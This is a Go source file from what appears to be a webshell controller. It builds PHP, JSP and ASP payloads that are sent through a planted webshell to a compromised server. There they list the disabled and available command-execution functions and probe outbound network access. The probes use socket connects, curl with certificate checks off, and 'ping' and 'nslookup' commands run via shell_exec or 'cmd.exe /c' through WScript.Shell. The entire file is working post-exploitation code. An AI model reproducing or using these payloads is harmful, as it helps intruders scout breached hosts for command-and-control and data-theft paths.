// egress.go 是「探测出网」的环境自适应实现（Ping / DNS 统一入口）。
//
// 设计目标（用户要求）：
//   - 不能假设目标机有 ping / nslookup / curl 等命令；
//   - 根据目标语言与运行环境选择可用手段（PHP 函数 / JDK Socket / .NET TcpClient / ASP ServerXMLHTTP），
//     命令只作为最后兜底；
//   - 最少 HTTP 包：所有目标 + DNS 探测打包进一次 webshell 请求，返回结构化结果。
package sysinfo

import (
	"context"
	"regexp"
	"strings"

	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
)

const (
	egressMarkStart = "===EGRESS_START==="
	egressMarkEnd   = "===EGRESS_END==="
)

// EgressItem 是单个目标的出网探测明细。
type EgressItem struct {
	Target    string `json:"target"`
	Kind      string `json:"kind"` // ip / domain
	Reachable bool   `json:"reachable"`
	Method    string `json:"method,omitempty"` // tcp80/tcp443/http/icmp/dns/...
	IP        string `json:"ip,omitempty"`
	Detail    string `json:"detail,omitempty"`
}

// egressTargetPattern 限制目标只含 IP / 域名常见字符：既防脚本注入，也避免协议里的 | 被破坏。
var egressTargetPattern = regexp.MustCompile(`^[A-Za-z0-9._:\-\[\]]{1,253}$`)

// SanitizeTargets 清洗并去重探测目标（非法项直接丢弃，避免注入目标端脚本）。
func SanitizeTargets(list []string) []string {
	seen := make(map[string]struct{}, len(list))
	out := make([]string, 0, len(list))
	for _, raw := range list {
		t := strings.TrimSpace(raw)
		if t == "" || !egressTargetPattern.MatchString(t) {
			continue
		}
		if _, dup := seen[t]; dup {
			continue
		}
		seen[t] = struct{}{}
		out = append(out, t)
	}
	return out
}

// EgressProbe 一次性探测 pingTargets（连通性）与 dnsTargets（域名解析）：
// 整个探测只发一个 webshell 请求。返回 (ping, dns) 两侧结果。
func EgressProbe(ctx context.Context, card *model.Card, run RunFn, pingTargets, dnsTargets []string) (ProbeResult, ProbeResult) {
	pingTargets = SanitizeTargets(pingTargets)
	dnsTargets = SanitizeTargets(dnsTargets)
	if len(pingTargets) == 0 && len(dnsTargets) == 0 {
		msg := "目标不能为空"
		return ProbeResult{Message: msg}, ProbeResult{Message: msg}
	}

	typ := strings.ToUpper(strings.TrimSpace(card.Type))
	var raw string
	switch typ {
	case "PHP":
		raw = phpEgressScript(pingTargets, dnsTargets)
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			raw = jpsexec.Call(jpsexec.OpEgress, strings.Join(pingTargets, ","), strings.Join(dnsTargets, ","))
			break
		}
		raw = jspEgressScript(pingTargets, dnsTargets)
	case "ASP":
		raw = aspEgressScript(pingTargets, dnsTargets)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			raw = jpsexec.CallDotNet(jpsexec.OpEgress, strings.Join(pingTargets, ","), strings.Join(dnsTargets, ","))
			break
		}
		raw = csgen.Egress(egressDialect(card), pingTargets, dnsTargets)
	default:
		raw = phpEgressScript(pingTargets, dnsTargets)
	}

	out, ok := run(ctx, "", raw)
	if !ok {
		msg := "执行失败：目标无响应"
		return ProbeResult{Message: msg}, ProbeResult{Message: msg}
	}
	return parseEgress(out, len(pingTargets) > 0, len(dnsTargets) > 0)
}

// egressDialect 与 command.DialectFor 同口径：隧道壳（ECDH/MAGIC）必须用 Response 方言。
func egressDialect(card *model.Card) csgen.Dialect {
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if connection.IsTunnel(connection.Resolve(lang, card.Encryptor)) {
		return csgen.DialectResponse
	}
	return csgen.DialectContext
}

// parseEgress 解析目标端回包的 C| / P| / D| 行。
func parseEgress(out string, wantPing, wantDNS bool) (ProbeResult, ProbeResult) {
	body := extractBetween(out, egressMarkStart, egressMarkEnd)
	if strings.TrimSpace(body) == "" {
		msg := "探测失败：目标没有返回结构化结果（可能无法执行脚本或输出被过滤）"
		return ProbeResult{Message: msg}, ProbeResult{Message: msg}
	}
	var pingItems, dnsItems []EgressItem
	caps := ""
	for _, line := range strings.Split(body, "\n") {
		line = strings.TrimSpace(line)
		parts := strings.Split(line, "|")
		if len(parts) < 2 {
			continue
		}
		switch parts[0] {
		case "C":
			caps = strings.TrimSpace(parts[1])
		case "P":
			if len(parts) < 7 {
				continue
			}
			pingItems = append(pingItems, EgressItem{
				Target: parts[1], Kind: parts[2], Reachable: parts[3] == "1",
				Method: parts[4], IP: parts[5], Detail: strings.TrimSpace(parts[6]),
			})
		case "D":
			if len(parts) < 6 {
				continue
			}
			dnsItems = append(dnsItems, EgressItem{
				Target: parts[1], Kind: parts[2], Reachable: parts[3] == "1",
				Method: parts[4], Detail: strings.TrimSpace(parts[5]),
			})
		}
	}
	return buildEgressResult(pingItems, caps, wantPing, true),
		buildEgressResult(dnsItems, caps, wantDNS, false)
}

func buildEgressResult(items []EgressItem, caps string, requested, isPing bool) ProbeResult {
	if !requested {
		return ProbeResult{}
	}
	if len(items) == 0 {
		msg := "探测失败：目标没有返回任何结果"
		return ProbeResult{Message: msg, Caps: caps}
	}
	var sb strings.Builder
	reachable := false
	for _, it := range items {
		if it.Reachable {
			reachable = true
		}
		if isPing {
			if it.Reachable {
				sb.WriteString(it.Target + ": 可达")
				if label := egressMethodLabel(it.Method); label != "" {
					sb.WriteString("（" + label)
					if it.Detail != "" {
						sb.WriteString(" · " + it.Detail)
					}
					sb.WriteString("）")
				} else if it.Detail != "" {
					sb.WriteString("（" + it.Detail + "）")
				}
			} else {
				sb.WriteString(it.Target + ": 不可达")
				if it.Detail != "" {
					sb.WriteString("（" + it.Detail + "）")
				}
			}
		} else {
			if it.Reachable {
				sb.WriteString(it.Target + ": 解析成功")
				ip := it.Detail
				if it.IP != "" {
					ip = it.IP
				}
				if ip != "" {
					sb.WriteString("（" + ip + "）")
				}
			} else {
				sb.WriteString(it.Target + ": 解析失败")
				if it.Detail != "" {
					sb.WriteString("（" + it.Detail + "）")
				}
			}
		}
		sb.WriteString("\n")
	}
	prefix := ""
	if !reachable && strings.TrimSpace(caps) == "" {
		prefix = "目标未提供可用的出网探测手段（网络函数与命令执行均被禁用）\n"
	}
	return ProbeResult{
		Success:   reachable,
		Reachable: reachable,
		Message:   prefix + strings.TrimRight(sb.String(), "\n"),
		Items:     items,
		Caps:      caps,
	}
}

func egressMethodLabel(method string) string {
	switch {
	case method == "tcp80":
		return "TCP 80"
	case method == "tcp443":
		return "TCP 443"
	case method == "http":
		return "HTTP"
	case method == "icmp":
		return "ICMP ping"
	case method == "ip":
		return "IP 直连"
	case method == "dotnet-dns", method == "gethostbyname", method == "dns_get_record", method == "checkdnsrr":
		return "DNS 解析"
	default:
		return ""
	}
}

// ---------------------------------------------------------------------------
// PHP：函数探测 + stream/fsockopen → curl → ping 兜底；DNS 走 gethostbyname 系
// ---------------------------------------------------------------------------

func phpEgressScript(pingTargets, dnsTargets []string) string {
	var b strings.Builder
	b.WriteString("$__df=','.str_replace(' ','',(function_exists('ini_get'))?@ini_get('disable_functions'):'').',';")
	b.WriteString("function __asp_eg_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}")
	b.WriteString("function __asp_eg_t($s){return str_replace(array('|',\"\\r\",\"\\n\"),' ',trim((string)$s));}")
	b.WriteString("function __asp_eg_isip($s){return preg_match('/^\\d{1,3}(\\.\\d{1,3}){3}$/',$s)===1;}")
	b.WriteString("$__caps=array();")
	b.WriteString("foreach(array('stream_socket_client','fsockopen','curl_init','gethostbyname','dns_get_record','checkdnsrr','shell_exec','exec','system','passthru') as $__f){if(__asp_eg_f($__f)){$__caps[]=$__f;}}")
	b.WriteString("$__win=(stripos(PHP_OS,'WIN')===0);")
	// ping 二进制是否存在：只有需要兜底时才用，先探测一次（单条命令，不进 HTTP 包次数）。
	b.WriteString("if(__asp_eg_f('exec')){$__o=array();$__rc=0;@exec(($__win?'where ping':'command -v ping').' 2>&1',$__o,$__rc);if($__rc===0){$__caps[]='ping';}}")
	b.WriteString("echo '" + egressMarkStart + "'.chr(10);")
	b.WriteString("echo 'C|'.implode(',',$__caps).chr(10);")

	// 连通性目标
	b.WriteString("$__pt=" + phpStringSlice(pingTargets) + ";")
	b.WriteString("foreach($__pt as $__t){")
	b.WriteString("$__t=trim($__t);if($__t==='')continue;$__t0=microtime(true);")
	b.WriteString("$__ip='';$__kind=__asp_eg_isip($__t)?'ip':'domain';$__ok=false;$__m='';$__dt='';")
	b.WriteString("if($__kind==='ip'){$__ip=$__t;}")
	b.WriteString("else{")
	b.WriteString("if(__asp_eg_f('gethostbyname')){$__r=@gethostbyname($__t);if(__asp_eg_isip($__r)){$__ip=$__r;$__dt='DNS '.$__r;}}")
	b.WriteString("if($__ip===''&&__asp_eg_f('dns_get_record')){$__ar=@dns_get_record($__t,DNS_A);if(is_array($__ar)&&isset($__ar[0]['ip'])){$__ip=$__ar[0]['ip'];$__dt='DNS '.$__ip;}}")
	b.WriteString("if($__ip===''){$__dt='DNS 失败';}")
	b.WriteString("}")
	// TCP 直连（只 connect，不发 HTTP 实际请求）
	b.WriteString("if(__asp_eg_f('stream_socket_client')||__asp_eg_f('fsockopen')){")
	b.WriteString("foreach(array(80,443) as $__p){if($__ok)break;")
	b.WriteString("if(__asp_eg_f('stream_socket_client')){$__fp=@stream_socket_client('tcp://'.$__t.':'.$__p,$__ec,$__em,1.5,STREAM_CLIENT_CONNECT);if($__fp){$__ok=true;$__m='tcp'.$__p;@fclose($__fp);}}")
	b.WriteString("else{$__fp=@fsockopen($__t,$__p,$__ec,$__em,2);if($__fp){$__ok=true;$__m='tcp'.$__p;@fclose($__fp);}}")
	b.WriteString("}}")
	// curl 兜底（HTTP 出网；能过目标机环境里的代理）
	b.WriteString("if(!$__ok&&__asp_eg_f('curl_init')&&__asp_eg_f('curl_exec')){")
	b.WriteString("$__ch=@curl_init('http://'.$__t.'/');")
	b.WriteString("if($__ch){@curl_setopt($__ch,CURLOPT_RETURNTRANSFER,true);@curl_setopt($__ch,CURLOPT_CONNECTTIMEOUT,2);@curl_setopt($__ch,CURLOPT_TIMEOUT,3);@curl_setopt($__ch,CURLOPT_SSL_VERIFYPEER,false);@curl_setopt($__ch,CURLOPT_SSL_VERIFYHOST,0);")
	b.WriteString("$__body=@curl_exec($__ch);$__err=(int)@curl_errno($__ch);$__code=(int)@curl_getinfo($__ch,CURLINFO_HTTP_CODE);@curl_close($__ch);")
	b.WriteString("if($__err===0&&$__code>0){$__ok=true;$__m='http';}}}")
	// ICMP 兜底：仅当 TCP/HTTP 全失败，且目标能执行命令时
	b.WriteString("if(!$__ok){$__fn='';foreach(array('shell_exec','exec','system','passthru') as $__f){if(__asp_eg_f($__f)){$__fn=$__f;break;}}")
	b.WriteString("if($__fn!==''){$__pc=($__win?'ping -n 1 -w 1200 ':'ping -c 1 -W 1 ').$__t.' 2>&1';$__po='';$__rc=-1;")
	b.WriteString("if($__fn==='shell_exec'){$__po=(string)@shell_exec($__pc);$__rc=($__po==='')?127:0;}")
	b.WriteString("elseif($__fn==='exec'){@exec($__pc,$__oa,$__rc);$__po=implode(\"\\n\",(array)$__oa);}")
	b.WriteString("elseif($__fn==='system'){ob_start();@system($__pc,$__rc);$__po=(string)ob_get_clean();}")
	b.WriteString("else{ob_start();@passthru($__pc,$__rc);$__po=(string)ob_get_clean();}")
	b.WriteString("if($__rc===0&&(stripos($__po,'ttl')!==false||stripos($__po,'bytes from')!==false||stripos($__po,'字节=')!==false)){$__ok=true;$__m='icmp';}")
	b.WriteString("elseif($__rc===127||stripos($__po,'not found')!==false||stripos($__po,'not recognized')!==false){$__dt=trim($__dt.' ping不可用');}")
	b.WriteString("else{$__dt=trim($__dt.' icmp失败');}}}")
	b.WriteString("$__ms=(int)round((microtime(true)-$__t0)*1000);")
	b.WriteString("echo 'P|'.$__t.'|'.$__kind.'|'.($__ok?1:0).'|'.$__m.'|'.$__ip.'|'.__asp_eg_t($__dt.' '.$__ms.'ms').chr(10);")
	b.WriteString("}")

	// DNS 目标
	b.WriteString("$__dt_list=" + phpStringSlice(dnsTargets) + ";")
	b.WriteString("foreach($__dt_list as $__t){")
	b.WriteString("$__t=trim($__t);if($__t==='')continue;")
	b.WriteString("$__isip=__asp_eg_isip($__t);$__ok=false;$__m='';$__ip='';$__d='';")
	b.WriteString("if($__isip){$__ok=true;$__ip=$__t;$__m='ip';$__d='IP 地址无需解析';}")
	b.WriteString("else{")
	b.WriteString("if(__asp_eg_f('gethostbyname')){$__r=@gethostbyname($__t);if(__asp_eg_isip($__r)){$__ip=$__r;$__ok=true;$__m='gethostbyname';}}")
	b.WriteString("if(!$__ok&&__asp_eg_f('dns_get_record')){$__ar=@dns_get_record($__t,DNS_A);if(is_array($__ar)&&isset($__ar[0]['ip'])){$__ip=$__ar[0]['ip'];$__ok=true;$__m='dns_get_record';}}")
	b.WriteString("if(!$__ok&&__asp_eg_f('checkdnsrr')){if(@checkdnsrr($__t,'A')){$__ok=true;$__m='checkdnsrr';}}")
	b.WriteString("if(!$__ok&&__asp_eg_f('shell_exec')){$__po=(string)@shell_exec('nslookup '.$__t.' 223.5.5.5 2>&1');if(stripos($__po,'address')!==false||stripos($__po,'Addresses')!==false){$__ok=true;$__m='nslookup';}}")
	b.WriteString("if(!$__ok){$__d='解析失败';}")
	b.WriteString("}")
	b.WriteString("echo 'D|'.$__t.'|'.($__isip?'ip':'domain').'|'.($__ok?1:0).'|'.$__m.'|'.__asp_eg_t($__ip.' '.$__d).chr(10);")
	b.WriteString("}")
	b.WriteString("echo '" + egressMarkEnd + "';")
	return b.String()
}

func phpStringSlice(list []string) string {
	var b strings.Builder
	b.WriteString("array(")
	for i, s := range list {
		if i > 0 {
			b.WriteString(",")
		}
		esc := strings.NewReplacer(`\`, `\\`, `'`, `\'`, "\r", "", "\n", "").Replace(s)
		b.WriteString("'" + esc + "'")
	}
	b.WriteString(")")
	return b.String()
}

// ---------------------------------------------------------------------------
// JSP：JDK Socket 直连 80/443 → InetAddress.isReachable 兜底；DNS 走 InetAddress
// ---------------------------------------------------------------------------

func jspEgressScript(pingTargets, dnsTargets []string) string {
	var b strings.Builder
	b.WriteString(`out.print("` + egressMarkStart + `\n");`)
	b.WriteString(`out.print("C|jdk-socket,dns,icmp\n");`)
	b.WriteString(`for (String __t : new String[]{` + jspStringList(pingTargets) + `}) {`)
	b.WriteString(`boolean __isIp = __t.matches("^\\d{1,3}(\\.\\d{1,3}){3}$");`)
	b.WriteString(`boolean __ok = false; String __m = ""; String __ip = ""; String __dt = "";`)
	b.WriteString(`try { java.net.InetAddress __ia = java.net.InetAddress.getByName(__t); __ip = __ia.getHostAddress(); if (!__isIp) __dt = "DNS " + __ip; } catch (Throwable __e) { if (!__isIp) __dt = "DNS 失败"; }`)
	b.WriteString(`for (int __p : new int[]{80, 443}) { if (__ok) break; try { java.net.Socket __s = new java.net.Socket(); __s.connect(new java.net.InetSocketAddress(__t, __p), 1500); __s.close(); __ok = true; __m = "tcp" + __p; } catch (Throwable __e) {} }`)
	b.WriteString(`if (!__ok) { try { java.net.InetAddress __ia = java.net.InetAddress.getByName(__t); if (__ia.isReachable(1500)) { __ok = true; __m = "icmp"; } else if (__dt.equals("")) __dt = "icmp 失败"; } catch (Throwable __e) {} }`)
	b.WriteString(`out.print("P|" + __t + "|" + (__isIp ? "ip" : "domain") + "|" + (__ok ? "1" : "0") + "|" + __m + "|" + __ip + "|" + __dt.replaceAll("[|\\r\\n]", " ") + "\n");`)
	b.WriteString(`}`)
	b.WriteString(`for (String __d : new String[]{` + jspStringList(dnsTargets) + `}) {`)
	b.WriteString(`boolean __isIp2 = __d.matches("^\\d{1,3}(\\.\\d{1,3}){3}$");`)
	b.WriteString(`boolean __ok2 = false; String __ip2 = ""; String __dt2 = "";`)
	b.WriteString(`if (__isIp2) { __ok2 = true; __ip2 = __d; __dt2 = "IP 地址无需解析"; } else { try { java.net.InetAddress __a2 = java.net.InetAddress.getByName(__d); __ip2 = __a2.getHostAddress(); __ok2 = true; } catch (Throwable __e2) { __dt2 = "解析失败"; } }`)
	b.WriteString(`out.print("D|" + __d + "|" + (__isIp2 ? "ip" : "domain") + "|" + (__ok2 ? "1" : "0") + "|jdk-dns|" + __ip2 + " " + __dt2 + "\n");`)
	b.WriteString(`}`)
	b.WriteString(`out.print("` + egressMarkEnd + `\n");`)
	return b.String()
}

func jspStringList(list []string) string {
	var b strings.Builder
	for i, s := range list {
		if i > 0 {
			b.WriteString(", ")
		}
		esc := strings.NewReplacer(`\`, `\\`, `"`, `\"`, "\r", "", "\n", "").Replace(s)
		b.WriteString(`"` + esc + `"`)
	}
	return b.String()
}

// ---------------------------------------------------------------------------
// ASP：MSXML2.ServerXMLHTTP 发 GET（DNS + 80 出网一次验证）→ WScript.Shell ping 兜底
// ---------------------------------------------------------------------------

func aspEgressScript(pingTargets, dnsTargets []string) string {
	nl := ` & vbCrLf`
	var b strings.Builder
	b.WriteString(`On Error Resume Next:`)
	b.WriteString(`Response.Write "` + egressMarkStart + `"` + nl + `:`)
	b.WriteString(`Response.Write "C|serverxmlhttp,ping"` + nl + `:`)
	b.WriteString(`Dim __t, __x, __sh, __ok, __m, __dt:`)
	// 连通性目标：ServerXMLHTTP GET http://target/（验证 DNS + 80 出网），失败再 ping
	b.WriteString(`For Each __t In Array(` + aspStringList(pingTargets) + `):`)
	b.WriteString(`__t = Trim(__t):`)
	b.WriteString(`If Len(__t) > 0 Then:`)
	b.WriteString(`__ok = False: __m = "": __dt = "":`)
	b.WriteString(`Set __x = Server.CreateObject("MSXML2.ServerXMLHTTP.6.0"):`)
	b.WriteString(`If Err.Number <> 0 Then Err.Clear: Set __x = Server.CreateObject("MSXML2.ServerXMLHTTP.3.0"):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`__x.setTimeouts 1500, 1500, 2000, 2000:`)
	b.WriteString(`__x.open "GET", "http://" & __t & "/", False:`)
	b.WriteString(`__x.send:`)
	b.WriteString(`If Err.Number = 0 Then __ok = True: __m = "http":`)
	b.WriteString(`Err.Clear:`)
	b.WriteString(`End If:`)
	b.WriteString(`If Not __ok Then:`)
	b.WriteString(`Set __sh = Server.CreateObject("WScript.Shell"):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`Set __x = __sh.Exec("cmd.exe /c ping -n 1 -w 1200 " & __t):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`__dt = __x.StdOut.ReadAll():`)
	b.WriteString(`If InStr(LCase(__dt), "ttl") > 0 Or InStr(__dt, "字节=") > 0 Then __ok = True: __m = "icmp":`)
	b.WriteString(`End If:`)
	b.WriteString(`End If:`)
	b.WriteString(`End If:`)
	b.WriteString(`Response.Write "P|" & __t & "|domain|" & IIf(__ok, "1", "0") & "|" & __m & "||" & Replace(Replace(Replace(__dt, "|", " "), vbCrLf, " "), vbLf, " ")` + nl + `:`)
	b.WriteString(`End If:`)
	b.WriteString(`Next:`)
	// DNS 目标：先用 ServerXMLHTTP 访问 http://域名/（能发出去就说明解析+出网都通），失败再 nslookup
	b.WriteString(`For Each __t In Array(` + aspStringList(dnsTargets) + `):`)
	b.WriteString(`__t = Trim(__t):`)
	b.WriteString(`If Len(__t) > 0 Then:`)
	b.WriteString(`__ok = False: __m = "": __dt = "":`)
	b.WriteString(`Set __x = Server.CreateObject("MSXML2.ServerXMLHTTP.6.0"):`)
	b.WriteString(`If Err.Number <> 0 Then Err.Clear: Set __x = Server.CreateObject("MSXML2.ServerXMLHTTP.3.0"):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`__x.setTimeouts 1500, 1500, 2000, 2000:`)
	b.WriteString(`__x.open "GET", "http://" & __t & "/", False:`)
	b.WriteString(`__x.send:`)
	b.WriteString(`If Err.Number = 0 Then __ok = True: __m = "http":`)
	b.WriteString(`Err.Clear:`)
	b.WriteString(`End If:`)
	b.WriteString(`If Not __ok Then:`)
	b.WriteString(`Set __sh = Server.CreateObject("WScript.Shell"):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`Set __x = __sh.Exec("cmd.exe /c nslookup " & __t & " 223.5.5.5"):`)
	b.WriteString(`If Err.Number = 0 Then:`)
	b.WriteString(`__dt = __x.StdOut.ReadAll():`)
	b.WriteString(`If InStr(__dt, "Address") > 0 Or InStr(__dt, "Addresses") > 0 Then __ok = True: __m = "nslookup":`)
	b.WriteString(`End If:`)
	b.WriteString(`End If:`)
	b.WriteString(`End If:`)
	b.WriteString(`Response.Write "D|" & __t & "|domain|" & IIf(__ok, "1", "0") & "|" & __m & "|" & Replace(Replace(Replace(Left(__dt, 120), "|", " "), vbCrLf, " "), vbLf, " ")` + nl + `:`)
	b.WriteString(`End If:`)
	b.WriteString(`Next:`)
	b.WriteString(`Response.Write "` + egressMarkEnd + `"` + nl)
	return b.String()
}

func aspStringList(list []string) string {
	var b strings.Builder
	for i, s := range list {
		if i > 0 {
			b.WriteString(",")
		}
		esc := strings.NewReplacer(`"`, `""`, "\r", "", "\n", "").Replace(s)
		b.WriteString(`"` + esc + `"`)
	}
	return b.String()
}
